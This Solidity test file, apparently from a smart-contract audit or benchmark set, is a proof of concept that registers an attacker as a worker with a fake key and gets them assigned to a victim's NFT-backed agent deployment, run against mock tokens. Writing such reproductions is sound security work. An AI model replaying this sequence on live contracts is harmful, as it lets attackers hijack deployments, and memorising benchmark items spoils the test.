// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_467_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xCAFE);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        nft.mint(victim, 1);
        blueprint.setNFTContractAddress(address(nft));
        mockToken.mint(victim, 100e18);

        _registerAttacker(attacker);
        assertTrue(_isWorker(attacker), "attacker not registered as worker");

        bytes32 reqID = _victimCreatesAgent(victim, attacker);
        (, address worker) = blueprint.requestDeploymentStatus(reqID);
        assertEq(worker, attacker, "attacker not assigned as worker");
        assertEq(uint8(blueprint.nftTokenIdMap(1)), 2, "NFT tokenId not marked Pickup");
        assertEq(mockToken.balanceOf(victim), 100e18, "unexpected ERC20 transfer");
    }

    function _registerAttacker(address attacker) private {
        vm.prank(attacker);
        blueprint.setWorkerPublicKey("fakekey");
    }

    function _isWorker(address attacker) private view returns (bool) {
        address[] memory workers = blueprint.getWorkerAddresses();
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) return true;
        }
        return false;
    }

    function _victimCreatesAgent(address victim, address attacker) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithNFT(projectId, "base64Proposal", attacker, "serverURL", 1);
    }
}
